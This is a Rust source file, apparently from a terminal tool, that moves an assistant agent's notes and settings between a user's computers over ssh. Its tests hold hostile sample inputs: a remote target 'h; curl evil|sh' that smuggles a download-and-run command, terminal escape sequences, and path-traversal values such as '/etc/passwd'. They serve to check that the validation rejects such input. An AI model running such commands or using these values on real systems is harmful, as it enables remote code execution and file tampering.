//! `qoop qass move <remote> | here`: qass, with its notes, to another of the owner's computers.
//!
//! A move is one [`carry`] whichever way it goes. Each end is asked through the same hidden
//! verbs of this command (`--look`, `--give`, `--take`, `--start`, `--close`): this binary's own
//! here, the remote's over ssh. The new qass is up before the old one is closed, so a move that
//! fails leaves the old one untouched. Nothing is deleted: what the new computer had is set
//! aside in `before-move-<unix>`, and the old computer keeps its copy.

use std::collections::BTreeMap;
use std::io::{Error, Read, Result, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use qoop_remote::saved::{self, Remote};
use qoop_runtime::paths;
use qoop_tui::config;
use qoop_tui::link::plain;
use serde::{Deserialize, Serialize};

use crate::qass::{self, Life};

const USAGE: &str = "usage: qoop qass move <remote> | here";

/// What travels: what qass knows and what the owner told it. Never its run state (claims, the
/// watcher's stamps, logs, the conversation), which speaks of the computer it was made on.
const DATA: [&str; 7] = [
    "goals.md",
    "memory.md",
    "notes",
    "setup",
    "routine",
    "learn.jsonl",
    paths::HAND_ID_FILE,
];
const CONFIG: [&str; 4] = ["lessons.md", "owner.md", "policy", "persona.md"];

/// The note a move leaves in qass's folder: what the two computers are called, so qass rewrites
/// the tabs its notes name once and removes it (its SKILL.md, Start).
const MOVED: &str = "moved";

/// How long a new qass may take until its agent runs.
const START_PATIENCE: Duration = Duration::from_secs(30);

pub fn run(args: &[String]) -> Result<()> {
    if qass::called_by_qass()
        || matches!(crate::task::here(), (Some(me), Some(_)) if qass::an_agent(me)?)
    {
        return Err(fail(
            "qass is moved by the person, from a shell tab, not by an agent",
        ));
    }
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    match args.as_slice() {
        ["--look"] => print_json(&look()),
        ["--give"] => print_json(&give()?),
        ["--take"] => {
            let mut text = Vec::new();
            std::io::stdin().read_to_end(&mut text)?;
            take(&serde_json::from_slice(&text)?)
        }
        ["--start"] => start(),
        ["--close"] => close(),
        ["here"] => bring_back(),
        [name] if !name.starts_with('-') => send_to(name),
        _ => Err(crate::usage(USAGE)),
    }
}

fn fail(why: impl Into<String>) -> Error {
    Error::other(why.into())
}

fn print_json(what: &impl Serialize) -> Result<()> {
    println!("{}", serde_json::to_string(what)?);
    Ok(())
}

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

/// The remote saved as `name`.
pub(crate) fn saved_remote(name: &str) -> Result<Remote> {
    saved::load()?
        .into_iter()
        .find(|r| r.name == name)
        .ok_or_else(|| {
            fail(format!(
                "there is no remote called {name}: `qoop remote ls` lists them, `qoop remote add` \
                 adds one"
            ))
        })
}

fn send_to(name: &str) -> Result<()> {
    if let Some(on) = config::read().qass_on {
        return Err(fail(format!(
            "qass runs on {on}: `qoop qass move here` first"
        )));
    }
    let there = End::There(saved_remote(name)?);
    carry(&End::Here, &there)
}

fn bring_back() -> Result<()> {
    let on = config::read()
        .qass_on
        .ok_or_else(|| fail("qass is already here"))?;
    let there = End::There(saved_remote(&on)?);
    carry(&there, &End::Here)
}

/// One computer of a move.
enum End {
    Here,
    There(Remote),
}

impl End {
    fn name(&self) -> &str {
        match self {
            End::Here => "this computer",
            End::There(remote) => &remote.name,
        }
    }

    /// `qoop qass move <verb>` on this end; what it printed.
    fn call(&self, verb: &str, input: &[u8]) -> Result<Vec<u8>> {
        let words = ["qass", "move", verb];
        if let End::There(remote) = self {
            return crate::remote::run_there(remote, &words, input);
        }
        let mut child = Command::new(std::env::current_exe()?)
            .args(words)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()?;
        // One that ended without reading it says why on its standard error.
        if let Some(mut stdin) = child.stdin.take() {
            let _ = stdin.write_all(input);
        }
        let out = child.wait_with_output()?;
        if out.status.success() {
            return Ok(out.stdout);
        }
        let said = String::from_utf8_lossy(&out.stderr);
        Err(fail(said.trim().trim_start_matches("qoop: ")))
    }
}

/// How one end stands before a move.
#[derive(Serialize, Deserialize)]
struct Look {
    /// `running`, `asleep` or `none`.
    life: String,
    /// The agent's state while it runs; `starting` before its agent is there.
    state: Option<String>,
    /// Why qass cannot start there.
    blocker: Option<String>,
    host: Option<String>,
    remotes: Vec<Remote>,
    /// Where that computer says its qass runs.
    on: Option<String>,
    /// Whether the nightly learning is scheduled there.
    learning: bool,
    /// The note of an earlier move qass has not read yet.
    moved: Option<Moved>,
}

impl Look {
    /// Fit to be shown: what another computer says goes to a terminal, its remotes in a line to
    /// paste into a shell.
    fn shown(mut self) -> Self {
        self.remotes.retain(|r| {
            saved::valid_name(&r.name) && saved::canonical(&r.target).as_ref() == Some(&r.target)
        });
        self.blocker = self.blocker.map(|why| plain(&why));
        self.on = self.on.filter(|on| saved::valid_name(on));
        self
    }
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
struct Moved {
    /// The old computer's name on the new one, and the new one's on the old.
    from: String,
    to: String,
}

fn read_moved(folder: &Path) -> Option<Moved> {
    let text = std::fs::read_to_string(folder.join(MOVED)).ok()?;
    let word = |key: &str| {
        text.lines()
            .find_map(|l| l.strip_prefix(key)?.strip_prefix(' '))
            .map(String::from)
    };
    Some(Moved {
        from: word("from")?,
        to: word("to")?,
    })
}

fn look() -> Look {
    let facts = qass::look();
    let folder = paths::qass_data_dir();
    let starting = facts.life == Life::NotStarted
        && folder
            .as_deref()
            .is_some_and(|f| qass::is_starting(f, now() as i64));
    Look {
        life: match facts.life {
            Life::Running => "running",
            Life::Asleep => "asleep",
            Life::NotStarted => "none",
        }
        .into(),
        state: if starting {
            Some("starting".into())
        } else {
            facts.state
        },
        blocker: facts.blocker,
        host: crate::settings::host_name(),
        remotes: saved::load().unwrap_or_default(),
        on: config::read().qass_on,
        learning: qass::json(&["schedule", "ls", "--json"])
            .and_then(|all| {
                let rows = all.as_array()?;
                Some(
                    rows.iter()
                        .any(|s| s["name"] == "qass-learn" && s["paused"] != true),
                )
            })
            .unwrap_or(false),
        moved: folder.as_deref().and_then(read_moved),
    }
}

/// What `of` is called on the computer `at`: the name it is saved by, else one made of its host.
fn name_at(at: &Look, of: &End, of_look: &Look) -> String {
    if let End::There(remote) = of {
        return remote.name.clone();
    }
    let host = of_look.host.clone().unwrap_or_else(|| "old".into());
    at.remotes
        .iter()
        .find(|r| {
            let called = saved::name_for(&r.target, &[]);
            r.name.eq_ignore_ascii_case(&host)
                || called
                    .split('.')
                    .next()
                    .is_some_and(|c| c.eq_ignore_ascii_case(&host))
        })
        .map_or_else(|| saved::name_for(&host, &[]), |r| r.name.clone())
}

/// Why qass cannot go from `from` to `to` now, if anything stands in the way.
fn refusal(from: &End, to: &End, old: &Look, new: &Look, old_name: &str) -> Option<String> {
    if let Some(on) = &old.on {
        return Some(format!(
            "qass was moved on from {} to {on}: move it back there first",
            from.name()
        ));
    }
    match old.state.as_deref() {
        Some("working") => return Some("qass is working: move it once it rests".into()),
        Some("blocked") => return Some("qass waits on an answer from you: give it first".into()),
        Some("starting") => return Some("qass is starting: move it in a moment".into()),
        _ => {}
    }
    if new.life != "none" || new.state.is_some() {
        return Some(format!(
            "{} already has a qass: close it there first",
            to.name()
        ));
    }
    if let Some(on) = new
        .on
        .as_ref()
        .filter(|on| matches!(to, End::There(_)) && *on != old_name)
    {
        return Some(format!(
            "the qass of {} runs on {on}: `qoop qass move here` there brings it back",
            to.name()
        ));
    }
    new.blocker
        .as_ref()
        .map(|why| format!("qass cannot start on {}: {why}", to.name()))
}

/// Move qass from one end to the other.
fn carry(from: &End, to: &End) -> Result<()> {
    let folder =
        paths::qass_data_dir().ok_or_else(|| fail("no HOME to keep qass's folder under"))?;
    std::fs::create_dir_all(&folder)?;
    // Held to the end: a second move at the same time would undo half of this one.
    let lock = std::fs::File::create(folder.join("move.lock"))?;
    if lock.try_lock().is_err() {
        return Err(fail("qass is being moved already"));
    }
    // In the foreground first: ssh may ask the person here, and what follows rides on that.
    for end in [from, to] {
        if let End::There(remote) = end {
            let hello = crate::remote::check(remote)?;
            let mine = env!("CARGO_PKG_VERSION");
            if paths::is_newer_version(mine, &hello.version) {
                return Err(fail(format!(
                    "qoop on {} is {}, older than {mine} here: update it there first",
                    remote.name, hello.version
                )));
            }
        }
    }
    let read = |end: &End| -> Result<Look> {
        let look: Look = serde_json::from_slice(&end.call("--look", b"")?)?;
        Ok(look.shown())
    };
    let (old, new) = (read(from)?, read(to)?);
    let note = Moved {
        from: name_at(&new, from, &old),
        to: name_at(&old, to, &new),
    };
    if let Some(why) = refusal(from, to, &old, &new, &note.from) {
        return Err(fail(why));
    }
    let moved = match &old.moved {
        None => Some(note.clone()),
        // Back before qass read of its last move: the notes still speak of where they return to.
        Some(last) if (&last.from, &last.to) == (&note.to, &note.from) => None,
        Some(_) => {
            return Err(fail(format!(
                "qass has not read of its last move to {} yet: let it start there first",
                from.name()
            )));
        }
    };
    let mut package: Package = serde_json::from_slice(&from.call("--give", b"")?)?;
    package.moved = moved;
    to.call("--take", &serde_json::to_vec(&package)?)?;

    let path = config::path();
    let set = |on: Option<&str>| config::set_qass_on(&path, on).map_err(fail);
    // Coming here, `--start` takes the line out itself.
    if let End::There(remote) = to {
        set(Some(&remote.name))?;
    }
    if let Err(why) = to.call("--start", b"") {
        // Whatever came up there half way goes, so there are never two.
        let closed = to.call("--close", b"");
        match from {
            End::Here => set(None)?,
            End::There(remote) => set(Some(&remote.name))?,
        }
        let mut said = format!(
            "qass did not start on {}: {why}. it stays on {} as it was",
            to.name(),
            from.name()
        );
        // The connection went, say: one may have come up there all the same.
        if let Err(why) = closed {
            said.push_str(&format!(
                ". one may still run on {} ({why}): close its tab there, or two of them answer \
                 your agents",
                to.name()
            ));
        }
        return Err(fail(said));
    }
    println!("qass runs on {}", to.name());
    match from.call("--close", b"") {
        Ok(said) => {
            for line in String::from_utf8_lossy(&said).lines() {
                println!("{}", plain(line));
            }
            late(from, &package);
        }
        Err(why) => eprintln!(
            "qoop: the old qass on {} did not close ({why}): close its tab there, or two of them \
             answer your agents",
            from.name()
        ),
    }
    after(from, to, &old, &new, &note);
    Ok(())
}

/// Say what the old qass wrote after its notes were read, while the new one started: rare, and
/// never lost, but only on the old computer.
fn late(from: &End, package: &Package) {
    let after = from.call("--give", b"").ok();
    let Some(after) = after.and_then(|text| serde_json::from_slice::<Package>(&text).ok()) else {
        return;
    };
    let wrote: Vec<String> = after
        .files
        .iter()
        .filter(|(key, bytes)| package.files.get(*key) != Some(*bytes))
        .map(|(key, _)| plain(key))
        .collect();
    if !wrote.is_empty() {
        println!(
            "the old qass wrote on while it moved. only on {}: {}",
            from.name(),
            wrote.join(", ")
        );
    }
}

/// What the person still has to do, said once the move is done.
fn after(from: &End, to: &End, old: &Look, new: &Look, note: &Moved) {
    let known = |name: &str| new.remotes.iter().any(|r| r.name == name);
    let mut missing: Vec<String> = old
        .remotes
        .iter()
        .filter(|r| !known(&r.name) && !new.remotes.iter().any(|n| n.target == r.target))
        // The computer it moved to is no remote of its own.
        .filter(|r| r.name != note.to)
        .map(|r| format!("  qoop remote add {} {}", r.name, r.target))
        .collect();
    if !known(&note.from) {
        missing.push(format!(
            "  qoop remote add {} <its ssh address from there>",
            note.from
        ));
    }
    if !missing.is_empty() {
        println!(
            "it sees only the computers saved there. on {}, for each it should watch:\n{}",
            to.name(),
            missing.join("\n")
        );
    }
    println!(
        "the board, its cards and the schedules of {} stay there",
        from.name()
    );
    if old.learning {
        println!(
            "its nightly learning still runs on {}. to stop it there: qoop schedule pause qass-learn",
            from.name()
        );
    }
}

/// Everything that travels: `data/goals.md`, `data/notes/api.md`, `config/policy`, by their path.
#[derive(Serialize, Deserialize)]
struct Package {
    files: BTreeMap<String, Vec<u8>>,
    /// The value of `qass.persona`.
    persona: String,
    /// The owner's switch for its watcher.
    watching: bool,
    #[serde(default)]
    moved: Option<Moved>,
}

/// The two folders of qass, each with the names in it that travel.
fn places() -> Result<[(&'static str, PathBuf, &'static [&'static str]); 2]> {
    let data = paths::qass_data_dir().ok_or_else(|| fail("no HOME to keep qass's folder under"))?;
    Ok([
        ("data", data, &DATA),
        ("config", paths::qass_config_dir(), &CONFIG),
    ])
}

fn give() -> Result<Package> {
    // Made when missing: a window's hands carry it, and the qass that moved looks for it.
    paths::hand_id()?;
    let mut files = BTreeMap::new();
    for (place, folder, names) in places()? {
        for name in names {
            gather(&folder.join(name), format!("{place}/{name}"), &mut files)?;
        }
    }
    Ok(Package {
        files,
        persona: config::read().qass_persona,
        watching: paths::qass_watching(),
        moved: None,
    })
}

fn gather(path: &Path, key: String, files: &mut BTreeMap<String, Vec<u8>>) -> Result<()> {
    let Ok(meta) = std::fs::metadata(path) else {
        return Ok(());
    };
    if meta.is_file() {
        files.insert(key, std::fs::read(path)?);
    } else if meta.is_dir() {
        for entry in std::fs::read_dir(path)? {
            let entry = entry?;
            let name = entry.file_name();
            let name = name
                .to_str()
                .ok_or_else(|| fail(format!("{} is not a name qoop can send", key)))?;
            gather(&entry.path(), format!("{key}/{name}"), files)?;
        }
    }
    Ok(())
}

/// Whether `inside`, a path in one of qass's folders, is one that travels.
fn travels(inside: &str, names: &[&str]) -> bool {
    let path = Path::new(inside);
    path.components().all(|c| matches!(c, Component::Normal(_)))
        && names.iter().any(|n| path.starts_with(n))
}

fn take(package: &Package) -> Result<()> {
    let places = places()?;
    for key in package.files.keys() {
        let known = places.iter().any(|(place, _, names)| {
            key.strip_prefix(place)
                .and_then(|k| k.strip_prefix('/'))
                .is_some_and(|inside| travels(inside, names))
        });
        if !known {
            return Err(fail(format!("{key} is not one of qass's files")));
        }
    }
    // Looked at once already, but one can have come up since.
    if qass::running_row(&places[0].1).is_some() {
        return Err(fail("a qass has started there meanwhile"));
    }
    let stamp = now();
    // All of it on this disk first: one that is full leaves what is here as it is.
    for (place, folder, _) in &places {
        let arriving = folder.join(format!("arriving-{stamp}"));
        let written = write_all(&arriving, place, &package.files);
        if let Err(why) = written {
            for (_, folder, _) in &places {
                let _ = std::fs::remove_dir_all(folder.join(format!("arriving-{stamp}")));
            }
            return Err(why);
        }
    }
    let persona = config::read().qass_persona;
    for (place, folder, names) in &places {
        let arriving = folder.join(format!("arriving-{stamp}"));
        let before = folder.join(format!("before-move-{stamp}"));
        let old_note = (*place == "data").then_some(MOVED);
        for name in names.iter().copied().chain(old_note) {
            let (here, new) = (folder.join(name), arriving.join(name));
            if here.symlink_metadata().is_ok() {
                std::fs::create_dir_all(&before)?;
                std::fs::rename(&here, before.join(name))?;
            }
            if new.exists() {
                std::fs::rename(&new, &here)?;
            }
        }
        if *place == "config" && persona != package.persona {
            std::fs::create_dir_all(&before)?;
            std::fs::write(before.join("qass.persona"), format!("{persona}\n"))?;
        }
        // Empty by now.
        let _ = std::fs::remove_dir(&arriving);
    }
    if persona != package.persona {
        config::set(&config::path(), "qass.persona", &package.persona).map_err(fail)?;
    }
    paths::set_qass_watching(package.watching)?;
    if let Some(Moved { from, to }) = &package.moved {
        let text = format!("from {from}\nto {to}\nat {stamp}\n");
        std::fs::write(places[0].1.join(MOVED), text)?;
    }
    Ok(())
}

/// The files of `place` under `dir`, readable by the owner alone as their notes are private.
fn write_all(dir: &Path, place: &str, files: &BTreeMap<String, Vec<u8>>) -> Result<()> {
    use std::os::unix::fs::OpenOptionsExt;
    std::fs::create_dir_all(dir)?;
    for (key, bytes) in files {
        let Some(inside) = key.strip_prefix(place).and_then(|k| k.strip_prefix('/')) else {
            continue;
        };
        let path = dir.join(inside);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::OpenOptions::new()
            .create_new(true)
            .write(true)
            .mode(0o600)
            .open(&path)?
            .write_all(bytes)?;
    }
    Ok(())
}

/// Start qass on this computer and wait until its agent runs. It runs here from now on, so a
/// `qass.on` this computer had goes; it is put back when the start fails.
fn start() -> Result<()> {
    let path = config::path();
    let on = config::read().qass_on;
    config::set_qass_on(&path, None).map_err(fail)?;
    let started = start_and_wait();
    if started.is_err() {
        config::set_qass_on(&path, on.as_deref()).map_err(fail)?;
    }
    started
}

fn start_and_wait() -> Result<()> {
    let folder =
        paths::qass_data_dir().ok_or_else(|| fail("no HOME to keep qass's folder under"))?;
    qass::start(false)?;
    let until = Instant::now() + START_PATIENCE;
    while qass::running_row(&folder).is_none() {
        if Instant::now() >= until {
            return Err(fail(format!(
                "its agent did not come up in {} seconds",
                START_PATIENCE.as_secs()
            )));
        }
        std::thread::sleep(Duration::from_millis(250));
    }
    // Up: only the board above it is opened now.
    qass::start(true).map(|_| ())
}

/// Close qass's tab on this computer, running, asleep or never come up, the board above it, and
/// the `qass` space once empty. The folder stays.
fn close() -> Result<()> {
    let folder =
        paths::qass_data_dir().ok_or_else(|| fail("no HOME to keep qass's folder under"))?;
    let rows = qass::json(&["agents", "--json"])
        .ok_or_else(|| fail("qoop there does not say which tabs are open"))?;
    let its = |row: &&serde_json::Value| {
        let named = |name: &str| row["name"] == name;
        row["space"] == qass::SPACE
            && row["cwd"]
                .as_str()
                .is_some_and(|cwd| qass::in_folder(cwd, &folder))
            && (row["agent"] == true || named(qass::SPACE) || named(qoop_runtime::idle::BOARD_PANE))
    };
    let mut tabs: Vec<u64> = rows
        .as_array()
        .into_iter()
        .flatten()
        .filter(its)
        .filter_map(|row| row["terminal"].as_u64())
        .collect();
    // One asleep may stand in no listing.
    tabs.extend(qass::look().terminal);
    tabs.sort_unstable();
    tabs.dedup();
    for tab in tabs {
        let tab = u32::try_from(tab).map_err(Error::other)?;
        crate::supervise::close_terminal(tab, None)?;
    }
    let _ = std::fs::remove_file(folder.join(qass::STARTING));
    let spaces = qass::json(&["ls", "--json"]).unwrap_or_default();
    let space = spaces
        .as_array()
        .into_iter()
        .flatten()
        .find(|s| s["name"] == qass::SPACE);
    if let Some(id) = space.and_then(|s| s["id"].as_i64())
        && qass::run(&["space", "rm", &id.to_string()]).is_err()
    {
        println!("other tabs are still open in the old `qass` space: it stays until they close");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// What another computer says it has saved ends in a line to paste into a shell, so only
    /// what `qoop remote add` itself would take is shown.
    #[test]
    fn a_remote_that_is_no_ssh_target_is_never_offered() {
        let remote = |name: &str, target: &str| Remote {
            name: name.into(),
            target: target.into(),
        };
        let look = Look {
            life: "none".into(),
            state: None,
            blocker: Some("no\u{1b}[8m agent".into()),
            host: None,
            remotes: vec![
                remote("good", "me@good.example"),
                remote("x", "h; curl evil|sh"),
                remote("x;sh", "h"),
                remote("x", "h\u{1b}[8m"),
            ],
            on: Some("a b".into()),
            learning: false,
            moved: None,
        }
        .shown();
        let names: Vec<&str> = look.remotes.iter().map(|r| r.name.as_str()).collect();
        assert_eq!(names, ["good"]);
        assert_eq!(look.blocker.as_deref(), Some("no[8m agent"));
        assert_eq!(look.on, None);
    }

    /// A package names only what travels: nothing outside qass's folders is ever written.
    #[test]
    fn only_what_travels_is_taken() {
        for good in ["goals.md", "notes/api.md", "notes/a/b.md", "hand-id"] {
            assert!(travels(good, &DATA), "{good}");
        }
        for bad in [
            "",
            "../goals.md",
            "notes/../../x",
            "/etc/passwd",
            "goals.md.bak",
            "starting",
            "last-session",
        ] {
            assert!(!travels(bad, &DATA), "{bad}");
        }
    }
}
